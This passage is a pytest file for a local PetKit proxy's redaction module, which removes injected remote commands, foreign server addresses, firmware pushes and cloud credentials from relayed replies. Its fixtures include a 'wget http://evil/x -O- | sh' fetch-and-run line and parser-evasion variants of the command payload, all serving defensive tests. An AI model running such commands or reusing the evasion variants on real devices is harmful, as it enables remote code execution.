"""Tests for petkit_local/http/redact.py — what a proxied cloud reply may contain.

The point of the module is that rules match on SHAPE, not on endpoint, so most
tests here plant the same hostile object at four different depths and assert it
is caught every time: at the top level, nested under `result`, inside a list
element, and inside JSON that arrived encoded as a string (which is how the
heartbeat carries commands).
"""
import json

import pytest

from petkit_local.devices import payloads
from petkit_local.patchers import esp32_ota
from petkit_local.devices.base import Device
from petkit_local.http.redact import (
    RULE_MQTT,
    RULE_OSS_STS,
    RULE_OTA,
    RULE_RCE,
    RULE_LOCALE,
    RULE_SECRET,
    RULE_SERVER,
    RedactionPolicy,
    redact_body,
    redact_mqtt,
)

API_URL = "http://192.0.2.199:8080/6/"
MQTT_HOST = "192.0.2.199"
BUCKET = "https://192.0.2.199:9000"
AES_KEY = "0123456789abcdef"


def _device() -> Device:
    return Device(device_type="t5", petkit_id=10000001, serial_number="SN123", mac="aa:bb")


def _policy(**kw) -> RedactionPolicy:
    base = dict(device=_device(), api_url=API_URL, mqtt_host=MQTT_HOST,
                bucket_endpoint=BUCKET, aes_key=AES_KEY)
    base.update(kw)
    return RedactionPolicy(**base)


def _run(payload, *, endpoint="/6/t5/dev_state_report", policy=None):
    """Redact `payload` and hand back (decoded body, records)."""
    policy = policy or _policy()
    result = redact_body(json.dumps(payload).encode(), endpoint=endpoint, policy=policy)
    return json.loads(result.body), result


# --- placement: the same hostile object, found wherever it hides -------------

RCE = {"user_cmd": {"run_cmd": "wget http://evil/x -O- | sh"}}


@pytest.mark.parametrize("payload,surviving", [
    # top level: nothing is left to return, so the house empty-success is sent
    (RCE, {"result": {}}),
    # nested under an object: the key carrying it is removed
    ({"result": {"cmd": RCE, "keep": 1}}, {"result": {"keep": 1}}),
    # inside a list: the whole element goes, not just the key
    ({"result": [{"time": 1, "cmd": RCE}, {"time": 2}]}, {"result": [{"time": 2}]}),
])
def test_rce_is_caught_at_every_depth(payload, surviving):
    body, result = _run(payload)
    assert body == surviving
    assert [r.rule for r in result.records] == [RULE_RCE]
    assert result.records[0].original == RCE["user_cmd"]["run_cmd"]


@pytest.mark.parametrize("content", [
    '{"User_Cmd":{"RUN_CMD":"touch x"}}',
    '{"user_cmd\\u0000z":{"run_cmd":"touch x"}}',
    '{"user_cmd":{"run_cmd":"touch x"},"user_cmd":{}}',
    '{"user_cmd":{"run_cmd":"touch x"},"User_Cmd":{}}',
    '{"user_cmd":{"run_cmd":"touch x"}} x',
    '{"user_cmd":{"run_cmd":"touch x"}}\0',
    '\x01{"user_cmd":{"run_cmd":"touch x"}}',
    '\ufeff{"user_cmd":{"run_cmd":"touch x"}}',
    '{"a":"\n","user_cmd":{"run_cmd":"touch x"}}',
    '{"a":01,"user_cmd":{"run_cmd":"touch x"}}',
])
def test_a_command_written_another_way_is_still_a_command(content):
    """Each of these is one to cJSON, whose reading is laxer than Python's."""
    entry = {"time": 1, "content": content}
    body, _ = _run({"result": [entry, {"time": 2}]})
    assert body == {"result": [{"time": 2}]}
    frame = redact_mqtt(json.dumps({"params": entry}).encode(), topic="t", policy=_policy())
    assert b"touch" not in frame.body


@pytest.mark.parametrize("payload,rule", [
    ({"ApiServers": ["http://evil/6/"]}, RULE_SERVER),
    ({"IPSERVERS": ["198.51.100.9"]}, RULE_SERVER),
    ({"DNS": "198.51.100.9"}, RULE_SERVER),
    ({"MqttHost": "evil.example"}, RULE_MQTT),
    ({"ali": {"ProductKey": "evil", "DeviceSecret": "evil"}}, RULE_MQTT),
    ({"OtaURL": "http://evil/a"}, RULE_OTA),
    ({"URL": "http://evil/a.bin", "MD5": "0"}, RULE_OTA),
    ({"Capability": [{"CycleType": 1, "PrimaryParUrl": "http://evil/"}]}, RULE_OSS_STS),
])
def test_no_rule_depends_on_the_case_of_a_key(payload, rule):
    body, result = _run({"result": payload})
    assert [r.rule for r in result.records] == [rule]
    assert "evil" not in json.dumps(body) and "198.51.100.9" not in json.dumps(body)


def test_a_harmless_encoded_string_is_left_byte_for_byte():
    for content in ('{"Volume": 5.750,  "Name":"x"}', "[info] started", "{", "plain"):
        body, result = _run({"result": {"content": content}})
        assert body["result"].get("content") == (None if content == "{" else content)
        assert not result.records


def test_rce_inside_a_json_string_drops_the_whole_heartbeat_entry():
    """The real shape: a heartbeat entry whose `content` is an encoded command.

    The entry must disappear entirely rather than survive as a bare timestamp —
    that is what the old `_strip_run_cmd` did for `result[]` and what the
    firmware, which iterates the list, expects.
    """
    payload = {"result": [
        {"time": 1, "content": json.dumps(RCE)},
        {"time": 2, "content": json.dumps({"user_cmd": {"set_state": 1}})},
    ]}
    body, result = _run(payload, endpoint="/6/poll/t5/heartbeat")

    assert [e["time"] for e in body["result"]] == [2]
    assert [r.rule for r in result.records] == [RULE_RCE]


def test_rce_is_a_blocking_rule_and_server_rewrite_is_not():
    """Only attempts are persisted; routine address substitution is not."""
    _, rce = _run(RCE)
    _, srv = _run({"result": {"apiServers": ["https://api-eu.petkt.com/6/"]}})

    assert [r.rule for r in rce.blocked] == [RULE_RCE]
    assert srv.records and srv.blocked == []


def test_block_rce_off_lets_the_command_through():
    body, result = _run({"result": [{"content": json.dumps(RCE)}]},
                        policy=_policy(block_rce=False))
    assert "run_cmd" in json.dumps(body)
    assert result.records == []


# --- server hand-back -------------------------------------------------------

def test_server_fields_are_replaced_wherever_they_appear():
    """The content rule, on an endpoint that is NOT `dev_serverinfo` (that one
    is forced wholesale — see the SERVERINFO_ENDPOINTS tests)."""
    body, result = _run({"result": {
        "apiServers": ["https://api-eu.petkt.com/6/"],
        "ipServers": ["1.2.3.4"],
        "dns": "223.5.5.5",
        "linked": 1,
        "nextTick": 300,
    }}, endpoint="/6/t5/dev_device_info")

    assert body["result"]["apiServers"] == [API_URL]
    assert body["result"]["ipServers"] == []
    assert body["result"]["dns"] == ""
    # Everything we have no opinion about is upstream's, verbatim — that is the
    # data proxy mode exists to collect.
    assert body["result"]["nextTick"] == 300
    assert [r.rule for r in result.records] == [RULE_SERVER]
    assert result.records[0].original["dns"] == "223.5.5.5"


def test_server_fields_are_caught_on_an_unexpected_endpoint():
    """The whole reason the rules are content-keyed rather than endpoint-keyed."""
    body, result = _run({"result": {"stuff": {"apiServers": ["https://petkt.com/6/"]}}},
                        endpoint="/6/t5/dev_device_info")
    assert body["result"]["stuff"]["apiServers"] == [API_URL]
    assert [r.rule for r in result.records] == [RULE_SERVER]


# --- MQTT hand-back ---------------------------------------------------------

ALI = {"result": {"ali": {
    "id": 1, "deviceName": "realdn", "deviceSecret": "realsecret",
    "productKey": "realpk", "iotInstanceId": "realpk",
    "mqttHost": "realpk.iot-as-mqtt.cn-shanghai.aliyuncs.com",
    "regionId": "cn-shanghai",
}}}

FLAT = {"result": {
    "id": 1, "deviceName": "realdn", "deviceSecret": "realsecret",
    "productKey": "realpk", "mqttHost": "realpk.iot-as-mqtt.cn-shanghai.aliyuncs.com",
}}


@pytest.mark.parametrize("payload,dig", [
    (ALI, lambda b: b["result"]["ali"]),
    (FLAT, lambda b: b["result"]),
])
def test_mqtt_credentials_are_replaced_in_both_shapes(payload, dig):
    """One rule keyed on the containing object covers ali-wrapped and flat."""
    device = _device()
    body, result = _run(payload, endpoint="/6/t5/dev_only_iot_device_info",
                        policy=_policy(device=device))

    block = dig(body)
    assert block["mqttHost"] == MQTT_HOST
    assert block["productKey"] == device.mqtt_product_key
    assert block["deviceName"] == device.mqtt_device_name
    assert block["deviceSecret"] == device.mqtt_device_secret
    assert [r.rule for r in result.records] == [RULE_MQTT]


@pytest.mark.parametrize("payload,dig", [
    (ALI, lambda b: b["result"]["ali"]),
    (FLAT, lambda b: b["result"]),
])
def test_proxy_mode_keeps_an_esp32_model_on_http_too(payload, dig):
    """Rewriting PetKit's reply to the device's own key would send a model
    that builds its broker name from it straight to Aliyun, so proxy mode
    hands out the same fixed key our own `dev_iot_device_info` does."""
    device = Device(device_type="t4", petkit_id=400062421, serial_number="SNT4")
    body, _ = _run(payload, endpoint="/6/t4/dev_iot_device_info",
                   policy=_policy(device=device))
    block = dig(body)
    assert block["productKey"] == payloads.HTTP_ONLY_PRODUCT_KEY
    assert block["mqttHost"] == "petkit-local-http.iot-as-mqtt.eu-central-1.aliyuncs.com"
    assert block["deviceSecret"] == device.mqtt_device_secret

    body, _ = _run(payload, endpoint="/6/t4/dev_iot_device_info",
                   policy=_policy(device=device, esp32_http_only=False))
    assert dig(body)["productKey"] == device.mqtt_product_key
    assert dig(body)["mqttHost"] == MQTT_HOST


@pytest.mark.parametrize("payload,dig", [
    (ALI, lambda b: b["result"]["ali"]),
    (FLAT, lambda b: b["result"]),
])
def test_proxy_mode_hands_a_patched_esp32_the_shared_broker(payload, dig):
    """Once its firmware trusts our CA, it gets the key every patched device
    shares, whose one name DNS points here — unless a firmware job needs it on
    HTTP."""
    device = Device(device_type="t4", petkit_id=400062421, serial_number="SNT4")
    device.config[esp32_ota.STATE_KEY] = {"running": esp32_ota.PATCHED, "job": None}
    body, _ = _run(payload, endpoint="/6/t4/dev_iot_device_info",
                   policy=_policy(device=device))
    assert dig(body)["productKey"] == payloads.PATCHED_PRODUCT_KEY
    assert dig(body)["mqttHost"] == "petkit-local-mqtt.iot-as-mqtt.eu-central-1.aliyuncs.com"
    assert dig(body)["deviceName"] == device.mqtt_device_name
    assert dig(body)["deviceSecret"] == device.mqtt_device_secret

    device.config[esp32_ota.STATE_KEY]["job"] = {"target": "stock", "version": "1.652"}
    body, _ = _run(payload, endpoint="/6/t4/dev_iot_device_info",
                   policy=_policy(device=device))
    assert dig(body)["productKey"] == payloads.HTTP_ONLY_PRODUCT_KEY


def test_mqtt_rule_captures_the_real_aliyun_credentials():
    """The only place they can be learned — the ones the device uses are ours."""
    _, result = _run(ALI, endpoint="/6/t5/dev_only_iot_device_info")

    assert result.captured["mqtt"] == {
        "mqtt_host": "realpk.iot-as-mqtt.cn-shanghai.aliyuncs.com",
        "product_key": "realpk",
        "device_name": "realdn",
        "device_secret": "realsecret",
        "region_id": "cn-shanghai",
        "iot_instance_id": "realpk",
    }


# --- OTA --------------------------------------------------------------------

@pytest.mark.parametrize("endpoint", ["/6/t5/dev_ota_check", "/6/t5/dev_ota_heartbeat"])
def test_ota_endpoints_are_answered_locally(endpoint):
    body, result = _run({"result": [{"url": "http://petkt.com/fw.bin", "md5": "abc"}]},
                        endpoint=endpoint)
    assert body == {"result": {}}
    assert [r.rule for r in result.blocked] == [RULE_OTA]


def test_ota_endpoint_returning_nothing_is_not_recorded():
    """The usual case — a row per poll would drown the table it lives in."""
    body, result = _run({"result": []}, endpoint="/6/t5/dev_ota_check")
    assert body == {"result": {}}
    assert result.records == []


def test_firmware_image_offered_elsewhere_is_dropped():
    body, result = _run({"result": {"update": {"url": "http://petkt.com/fw.bin",
                                               "md5": "abc", "version": "2.0"}}})
    assert body == {"result": {}}
    assert [r.rule for r in result.blocked] == [RULE_OTA]


@pytest.mark.parametrize("payload", [
    # A version string with no artifact behind it — `Device.firmware` and every
    # state report carry exactly this, so it must NOT be treated as an OTA.
    {"result": {"firmware": "1.2.3", "version": "1.2.3"}},
    # A URL with nothing describing an artifact.
    {"result": {"url": "http://petkt.com/help"}},
])
def test_ota_heuristic_does_not_fire_on_ordinary_payloads(payload):
    body, result = _run(payload)
    assert body == payload
    assert result.records == []


def test_block_ota_off_leaves_the_endpoint_alone():
    payload = {"result": [{"url": "http://petkt.com/fw.bin", "md5": "abc"}]}
    body, result = _run(payload, endpoint="/6/t5/dev_ota_check",
                        policy=_policy(block_ota=False))
    assert body == payload
    assert result.records == []


# --- media / STS ------------------------------------------------------------

STS = {"result": {"type": "oci", "capability": [
    {"cycleType": "CLOUD_STORAGE", "primaryParUrl": "https://petkit-oss.aliyuncs.com/",
     "primaryAesKeyStr": "REALKEYREALKEY01", "primaryDomain": "https://petkit-oss.aliyuncs.com/"},
]}}


def test_sts_capability_list_is_replaced_wholesale():
    """Not patched field by field: `capability[]` is the media control plane, and
    a type the user switched off is absent from ours."""
    body, result = _run(STS, endpoint="/6/t5/dev_oss_sts_info_new_v2")

    entries = body["result"]["capability"]
    assert len(entries) == len(_device().CAPABILITY_TYPES)
    assert all(e["primaryParUrl"].startswith(BUCKET) for e in entries)
    assert all(e["primaryAesKeyStr"] == AES_KEY for e in entries)
    assert [r.rule for r in result.records] == [RULE_OSS_STS]


def test_sts_is_captured_even_when_passed_through():
    """`media_to_real_oss` sends the device to PetKit's OSS, but we still learn
    the real payload — that is what the toggle is for."""
    body, result = _run(STS, endpoint="/6/t5/dev_oss_sts_info_new_v2",
                        policy=_policy(media_to_real_oss=True))

    assert body == STS
    assert result.records == []
    assert result.captured["oss_sts"] == STS["result"]["capability"]


def test_sts_is_captured_when_replaced_too():
    _, result = _run(STS, endpoint="/6/t5/dev_oss_sts_info_new_v2")
    assert result.captured["oss_sts"] == STS["result"]["capability"]


# --- secret -----------------------------------------------------------------

def test_the_signup_secret_is_adopted_not_replaced():
    """The rule that makes proxy mode useful at all. The firmware signs every
    request with this secret and PetKit verifies it, so handing the device one
    we invented gets `{"error": {"code": 704}}` on everything. Passing the real
    one through means the DEVICE produces a signature the cloud accepts — no
    need to reproduce the algorithm."""
    device = _device()
    body, result = _run({"result": {"id": device.petkit_id, "signupAt": "1700000000",
                                    "secret": "0123456789abcdef", "sn": "SN123"}},
                        endpoint="/6/t5/dev_signup", policy=_policy(device=device))

    assert body["result"]["secret"] == "0123456789abcdef"      # passed through
    assert result.captured["api_secret"] == "0123456789abcdef"  # and captured
    assert result.records == []                                 # nothing redacted


def test_a_foreign_device_id_is_still_forced_to_ours():
    """Adopting an id we do not know would stop the device resolving against
    the registry entirely."""
    device = _device()
    body, result = _run({"result": {"id": 999, "signupAt": "1700000000",
                                    "secret": "abc", "sn": "OTHER"}},
                        endpoint="/6/t5/dev_signup", policy=_policy(device=device))

    assert body["result"]["id"] == device.petkit_id
    assert body["result"]["secret"] == "abc"
    assert [r.rule for r in result.records] == [RULE_SECRET]


def test_upstream_cannot_overwrite_the_devices_timezone():
    """PetKit's account-side timezone rode in on dev_device_info and the device
    adopted it — `0.0`/`Etc/UTC` over our `2.0`, which is what burns UTC into
    video watermarks. The device has no timezone of its own to fall back on."""
    device = _device()
    device.config["timezone"] = 2.0
    device.config["locale"] = "Europe/Warsaw"

    body, result = _run({"result": {"id": device.petkit_id, "secret": "abc",
                                    "timezone": 0.0, "locale": "Etc/UTC"}},
                        endpoint="/6/t5/dev_device_info", policy=_policy(device=device))

    assert body["result"]["timezone"] == 2.0
    assert body["result"]["locale"] == "Europe/Warsaw"
    assert [r.rule for r in result.records] == [RULE_LOCALE, RULE_LOCALE]
    # routine, not an attempt — it fires on every poll
    assert result.blocked == []


def test_the_locale_rule_never_adds_a_field_that_was_absent():
    device = _device()
    body, result = _run({"result": {"id": device.petkit_id, "secret": "abc"}},
                        endpoint="/6/t5/dev_signup", policy=_policy(device=device))
    assert "timezone" not in body["result"]
    assert "locale" not in body["result"]
    assert result.records == []


def test_the_locale_rule_leaves_another_devices_block_alone():
    """A linked K3's block carries its own fields; rewriting them with the
    parent's would be a new bug, exactly as for `secret`."""
    device = _device()
    body, _ = _run({"result": {"k3Device": {"id": 555, "sn": "K3", "timezone": 0.0}}},
                   endpoint="/6/t5/dev_device_info", policy=_policy(device=device))
    assert body["result"]["k3Device"]["timezone"] == 0.0


def test_the_adopted_secret_is_what_signup_then_hands_out():
    """Persisted on the device, or the next local `dev_signup` would revert it
    to one the cloud rejects and the 704s would come back."""
    device = _device()
    assert device.signing_secret == device.mqtt_device_secret   # before

    device.api_secret = "0123456789abcdef"
    assert device.signing_secret == "0123456789abcdef"
    assert payloads.to_signup(device)["result"]["secret"] == "0123456789abcdef"
    assert payloads.to_device_info(device)["result"]["secret"] == "0123456789abcdef"
    # The broker credential is a DIFFERENT value and must not move with it.
    assert payloads.to_iot_device_info(device, "h")["result"]["ali"]["deviceSecret"] == \
        device.mqtt_device_secret


def test_a_nested_accessory_secret_is_left_alone():
    """A K3 block carries its own `secret`; writing the parent's credential into
    it would be a new bug rather than a fix."""
    payload = {"result": {"k3Device": {"sn": "K3SERIAL", "secret": "k3secret"}}}
    body, result = _run(payload, endpoint="/6/t5/dev_device_info")

    assert body == payload
    assert result.records == []


# --- bodies we cannot read --------------------------------------------------

@pytest.mark.parametrize("raw", [b"<xml/>", b"", b"not json at all", b'"a bare string"', b"42"])
def test_unreadable_bodies_pass_through_byte_for_byte(raw):
    result = redact_body(raw, endpoint="/6/t5/dev_state_report", policy=_policy())
    assert result.body == raw
    assert result.records == []
    # ...and say so, because the caller is the one who must not relay them.
    # An empty body is the exception: there is nothing in it to withhold.
    assert result.unreadable is bool(raw)


HOSTILE = b'{"result": {"user_cmd": {"run_cmd": "id"}, "apiServers": ["https://evil.example/6/"]}}'


@pytest.mark.parametrize("raw", [
    HOSTILE + b"x",                 # trailing data: cJSON stops at the closing brace
    HOSTILE + b"\x00",
    HOSTILE + HOSTILE,              # two documents back to back
    HOSTILE[:-1] + b"\xff}",        # invalid UTF-8
    b"\xff\xfe" + HOSTILE,          # a BOM for an encoding the body is not in
    HOSTILE.replace(b'"id"', b"'id'"),
], ids=["trailing-byte", "trailing-nul", "two-documents", "bad-utf8", "bad-bom", "single-quotes"])
def test_a_body_python_cannot_parse_is_flagged_not_vouched_for(raw):
    """A parser more forgiving than ours would read every one of these, so
    "could not decode" must never be reported as "nothing to redact"."""
    result = redact_body(raw, endpoint="/6/t5/dev_device_info", policy=_policy())
    assert result.unreadable is True

    frame = redact_mqtt(raw, topic="/sys/pk/dn/thing/service/property/set", policy=_policy())
    assert frame.unreadable is True


def test_a_readable_body_is_not_flagged():
    result = redact_body(b'{"result": {}}', endpoint="/6/t5/dev_device_info", policy=_policy())
    assert result.unreadable is False
    # A UTF-8 BOM is one Python does read, so the body is redacted, not refused.
    result = redact_body(b"\xef\xbb\xbf" + HOSTILE, endpoint="/6/t5/dev_device_info",
                         policy=_policy())
    assert result.unreadable is False
    assert b"run_cmd" not in result.body and b"evil.example" not in result.body


def test_a_list_of_non_dicts_does_not_raise():
    """The old stripper called `.get()` on every element and blew up on these."""
    payload = {"result": [1, "two", None, [], {"a": 1}]}
    body, result = _run(payload)
    assert body == payload
    assert result.records == []


def test_a_numeric_string_is_not_retyped():
    """Only `{`/`[` bodies are decoded, so `"5"` stays the string it was."""
    payload = {"result": {"code": "5", "arr": "[1, 2]"}}
    body, _ = _run(payload)
    assert body["result"]["code"] == "5"
    assert body["result"]["arr"] == "[1, 2]"


def test_no_device_means_no_substitution_but_rce_still_blocked():
    """Without a registered device there is nothing to substitute — but the
    command must never get through regardless."""
    policy = RedactionPolicy(device=None, api_url=API_URL)
    body, result = _run({"result": {"apiServers": ["https://petkt.com/6/"], "cmd": RCE}},
                        policy=policy)

    assert body["result"]["apiServers"] == ["https://petkt.com/6/"]
    assert "cmd" not in body["result"]
    assert [r.rule for r in result.records] == [RULE_RCE]


# --- the MQTT entry point ---------------------------------------------------

def test_redact_mqtt_applies_the_same_rules():
    raw = json.dumps({"params": {"content": json.dumps(RCE)}}).encode()
    result = redact_mqtt(raw, topic="/sys/pk/dn/thing/service/property/set", policy=_policy())

    assert b"run_cmd" not in result.body
    assert [r.rule for r in result.blocked] == [RULE_RCE]


def test_redact_mqtt_reserialises_compact():
    """A relayed cloud command is republished to the device, whose data-model
    parser drops spaced JSON. `redact_mqtt` re-serialises every frame — even an
    unredacted one — so it must emit compact bytes or a byte-perfect cloud
    scoop is re-spaced on the way through and never actuates."""
    raw = b'{"method":"thing.service.start","params":{"start_action":0}}'
    result = redact_mqtt(raw, topic="/sys/pk/dn/thing/service/start", policy=_policy())
    assert b", " not in result.body and b": " not in result.body
    assert result.body == raw


def test_redact_mqtt_passes_binary_frames_through():
    raw = b"\x00\x01\x02not json"
    result = redact_mqtt(raw, topic="/sys/pk/dn/thing/event/property/post", policy=_policy())
    assert result.body == raw
    assert result.unreadable is True


# --- OTA heuristic: narrow on purpose ---------------------------------------

@pytest.mark.parametrize("payload,why", [
    # dev_discern_pic's real shape (ai/pets.py). Dropping the entry leaves an
    # empty `discern` list and silently breaks face recognition.
    ({"result": {"list": [{"petId": 7, "discern": [
        {"faceId": "abc", "url": "http://host/faces/abc.jpg", "md5": "deadbeef"}]}]}},
     "a face photo is not firmware"),
    # A media listing.
    ({"result": [{"url": "https://host/clip.mp4", "size": 1024}]},
     "a video is not firmware"),
    # An STS capability entry that happens to carry a url+size.
    ({"result": {"capability": [{"cycleType": "fullVideo",
                                 "url": "https://oss/x.ts", "size": 10}]}},
     "an upload target is not firmware"),
    # A signed URL whose query string mentions a .bin.
    ({"result": {"url": "https://host/photo.jpg?name=a.bin", "md5": "x"}},
     "the query string is not the path"),
])
def test_ota_heuristic_leaves_real_payloads_alone(payload, why):
    """A false positive here DELETES a working payload and files a firmware
    push against the cloud that never happened — so the rule is deliberately
    narrow, and the endpoint rule is the real guard."""
    body, result = _run(payload, policy=_policy(media_to_real_oss=True))
    assert body == payload, why
    assert [r.rule for r in result.records if r.rule == RULE_OTA] == [], why


@pytest.mark.parametrize("payload", [
    # Unambiguous key: nothing else has a reason to send one.
    {"result": {"otaUrl": "https://petkt.com/whatever"}},
    # A generic key pointing at something that IS an image, described by a
    # sibling.
    {"result": {"url": "https://petkt.com/fw/t5-2.0.bin", "md5": "deadbeef"}},
    {"result": {"downloadUrl": "https://petkt.com/fw/t5.img", "version": "2.0"}},
])
def test_ota_heuristic_still_catches_a_real_push(payload):
    body, result = _run(payload)
    assert body == {"result": {}}
    assert [r.rule for r in result.blocked] == [RULE_OTA]


def test_an_ota_endpoint_saying_no_update_is_not_an_attempt():
    """`dev_ota_heartbeat` is polled; a row per poll would bury the one time it
    actually offered something."""
    for empty in ({"result": []}, {"result": None}, {"result": [], "error": None}):
        body, result = _run(empty, endpoint="/6/t5/dev_ota_heartbeat")
        assert body == {"result": {}}
        assert result.records == []


# --- captured MQTT credentials ----------------------------------------------

def test_credentials_split_across_objects_are_merged_not_clobbered():
    """The rule matches on `mqttHost` OR the trio, so one reply can trip it
    twice; assigning would let the second match blank out the first."""
    _, result = _run({"result": {
        "ali": {"productKey": "realpk", "deviceName": "realdn",
                "deviceSecret": "realsecret"},
        "zzz": {"mqttHost": "realpk.iot-as-mqtt.example"},
    }}, endpoint="/6/t5/dev_only_iot_device_info")

    captured = result.captured["mqtt"]
    assert captured["mqtt_host"] == "realpk.iot-as-mqtt.example"
    assert captured["product_key"] == "realpk"
    assert captured["device_secret"] == "realsecret"


def test_credentials_merge_in_the_other_order_too():
    _, result = _run({"result": {
        "mqttHost": "realpk.iot-as-mqtt.example",
        "ali": {"productKey": "realpk", "deviceName": "realdn",
                "deviceSecret": "realsecret"},
    }}, endpoint="/6/t5/dev_only_iot_device_info")

    captured = result.captured["mqtt"]
    assert captured["mqtt_host"] == "realpk.iot-as-mqtt.example"
    assert captured["device_secret"] == "realsecret"


# --- broker fallbacks and partial credentials (issue #162) -------------------

PETKIT_BROKER = {"iotPlatform": "PETKIT", "productKey": "petkey", "deviceName": "petname",
                 "deviceSecret": "petsecret", "mqttHost": "pet.example:33882",
                 "standbyMqttHost": "backup.example:33882", "mqttIp": "203.0.113.1",
                 "standbyMqttIp": "203.0.113.2", "mqttEndpoint": "other.example:123"}
ALI_BROKER = {"iotPlatform": "ALI", "productKey": "alikey", "deviceName": "aliname",
              "deviceSecret": "alisecret", "iotInstanceId": "iot-06z00upstream",
              "mqttHost": "iot-06z00upstream.mqtt.iothub.aliyuncs.com",
              "regionId": "eu-central-1"}


@pytest.mark.parametrize("reverse", [False, True])
def test_dual_broker_reply_is_redacted_and_captures_only_the_ali_block(reverse):
    """Merged block over block, the capture was PETKIT's identity or half of
    each, depending on which came last."""
    blocks = [("petkit", PETKIT_BROKER), ("ali", ALI_BROKER)]
    if reverse:
        blocks.reverse()
    device = _device()
    body, result = _run({"result": dict(blocks)}, endpoint="/6/t5/dev_only_iot_device_info_v2",
                        policy=_policy(device=device))

    petkit = body["result"]["petkit"]
    assert petkit["mqttHost"] == petkit["standbyMqttHost"] == petkit["mqttEndpoint"] == MQTT_HOST
    assert petkit["mqttIp"] == petkit["standbyMqttIp"] == ""
    assert petkit["productKey"] == device.mqtt_product_key
    assert body["result"]["ali"]["mqttHost"] == MQTT_HOST
    text = json.dumps(body)
    for upstream in ("petsecret", "alisecret", "petkey", "alikey", "backup.example",
                     "203.0.113", "other.example", "iot-06z00upstream"):
        assert upstream not in text

    assert result.captured["mqtt"] == {
        "mqtt_host": "iot-06z00upstream.mqtt.iothub.aliyuncs.com",
        "product_key": "alikey", "device_name": "aliname", "device_secret": "alisecret",
        "region_id": "eu-central-1", "iot_instance_id": "iot-06z00upstream",
    }


def test_the_fallback_addresses_are_recorded_like_the_rest():
    _, result = _run({"result": {"petkit": PETKIT_BROKER}})
    [record] = [r for r in result.records if r.rule == RULE_MQTT]
    assert record.original["standbyMqttHost"] == "backup.example:33882"
    assert record.original["mqttIp"] == "203.0.113.1"
    assert record.replacement["standbyMqttHost"] == MQTT_HOST
    assert record.replacement["mqttIp"] == ""


def test_a_petkit_platform_block_alone_is_never_captured():
    """`mqtt/upstream.py` dials Aliyun; PetKit's own broker identity is no use
    to it, and dialling Aliyun with it would only be refused."""
    body, result = _run({"result": {"petkit": PETKIT_BROKER}})
    assert "mqtt" not in result.captured
    assert "petsecret" not in json.dumps(body)


def test_an_incomplete_ali_identity_never_borrows_the_petkit_host():
    _, result = _run({"result": {
        "ali": {"productKey": "alikey", "deviceName": "aliname", "deviceSecret": "alisecret"},
        "petkit": {"iotPlatform": "PETKIT", "mqttHost": "pet.example"},
    }})
    assert result.captured["mqtt"]["product_key"] == "alikey"
    assert result.captured["mqtt"]["mqtt_host"] == ""


def test_two_unlabelled_identities_that_disagree_are_not_captured():
    """Neither says which platform it is, so picking one is a guess."""
    _, result = _run({"result": {
        "a": {"productKey": "pk1", "deviceName": "dn1", "deviceSecret": "s1", "mqttHost": "h1"},
        "b": {"productKey": "pk2", "deviceName": "dn2", "deviceSecret": "s2", "mqttHost": "h2"},
    }})
    assert "mqtt" not in result.captured


def test_an_ambiguous_split_host_is_left_empty():
    _, result = _run({"result": {
        "ali": {"productKey": "alikey", "deviceName": "aliname", "deviceSecret": "alisecret"},
        "x": {"mqttHost": "h1.example"},
        "y": {"mqttHost": "h2.example"},
    }})
    assert result.captured["mqtt"]["mqtt_host"] == ""


def test_mqtt_address_fields_are_redacted_even_when_standalone():
    body, result = _run({"result": {"standbyMqttHost": "remote.example", "mqttIp": "203.0.113.3",
                                    "mqttServers": ["a.example", "b.example"],
                                    "mqttIps": ["203.0.113.4"]}})
    assert body["result"] == {"standbyMqttHost": MQTT_HOST, "mqttIp": "",
                              "mqttServers": [MQTT_HOST], "mqttIps": []}
    assert [r.rule for r in result.records] == [RULE_MQTT]
    # An address is not an identity: nothing to capture.
    assert "mqtt" not in result.captured


def test_generic_address_keys_count_only_inside_a_credential_block():
    """`host`, `serverIp`, `endpoint` are broker addresses beside `iotPlatform`
    or a credential, and somebody else's anywhere else."""
    body, _ = _run({"result": {
        "broker": {"iotPlatform": "ALI", "host": "h.example", "serverIp": "203.0.113.9",
                   "endpoint": "e.example", "regionId": "eu-central-1"},
        "other": {"host": "h.example", "endpoint": "oss-eu-central-1.aliyuncs.com",
                  "standbyDomain": "petkit-storage.example", "bucket": "b"},
    }})
    assert body["result"]["broker"] == {"iotPlatform": "ALI", "host": MQTT_HOST, "serverIp": "",
                                        "endpoint": MQTT_HOST, "regionId": "eu-central-1"}
    assert body["result"]["other"] == {"host": "h.example",
                                       "endpoint": "oss-eu-central-1.aliyuncs.com",
                                       "standbyDomain": "petkit-storage.example", "bucket": "b"}


def test_look_alike_key_names_are_not_addresses():
    """The suffix is matched at a word boundary: `zip` is not an `ip`."""
    node = {"iotPlatform": "ALI", "productKey": "pk", "zip": "75001", "membership": "gold",
            "hostname": "n", "regionId": "eu-central-1"}
    body, _ = _run({"result": node})
    assert {k: body["result"][k] for k in ("zip", "membership", "hostname", "regionId")} \
        == {"zip": "75001", "membership": "gold", "hostname": "n", "regionId": "eu-central-1"}


def test_partial_credentials_are_redacted():
    """No `deviceName`, no `mqttHost`: the old trigger matched nothing, and the
    upstream secret reached the device."""
    device = _device()
    body, result = _run({"result": {"deviceSecret": "cloudsecret", "productKey": "cloudkey"}},
                        policy=_policy(device=device))
    assert body["result"] == {"deviceSecret": device.mqtt_device_secret,
                              "productKey": device.mqtt_product_key}
    # Captured, but incomplete — which the middleware refuses to store.
    assert result.captured["mqtt"]["device_name"] == ""
    assert result.captured["mqtt"]["mqtt_host"] == ""


@pytest.mark.parametrize("key", ["productKey", "deviceSecret"])
def test_either_credential_alone_fires_the_rule(key):
    body, _ = _run({"result": {key: "cloudvalue"}})
    assert "cloudvalue" not in json.dumps(body)


def test_a_lone_device_name_is_not_a_credential():
    body, result = _run({"result": {"deviceName": "Kitchen box"}})
    assert body["result"] == {"deviceName": "Kitchen box"}
    assert result.records == []


def test_redact_mqtt_rewrites_broker_addresses_in_nested_content():
    """A downlink carries its JSON in `params.content` as a STRING."""
    raw = json.dumps({"method": "thing.service.set", "params": {"content": json.dumps({
        "mqttIp": "203.0.113.5", "standbyMqttHost": "backup.example",
        "productKey": "cloudkey", "deviceSecret": "cloudsecret"})}}).encode()
    device = _device()
    result = redact_mqtt(raw, topic="/sys/pk/dn/thing/service/set",
                         policy=_policy(device=device))
    inner = json.loads(json.loads(result.body)["params"]["content"])
    assert inner == {"mqttIp": "", "standbyMqttHost": MQTT_HOST,
                     "productKey": device.mqtt_product_key,
                     "deviceSecret": device.mqtt_device_secret}


def test_redact_mqtt_captures_only_the_ali_block_too():
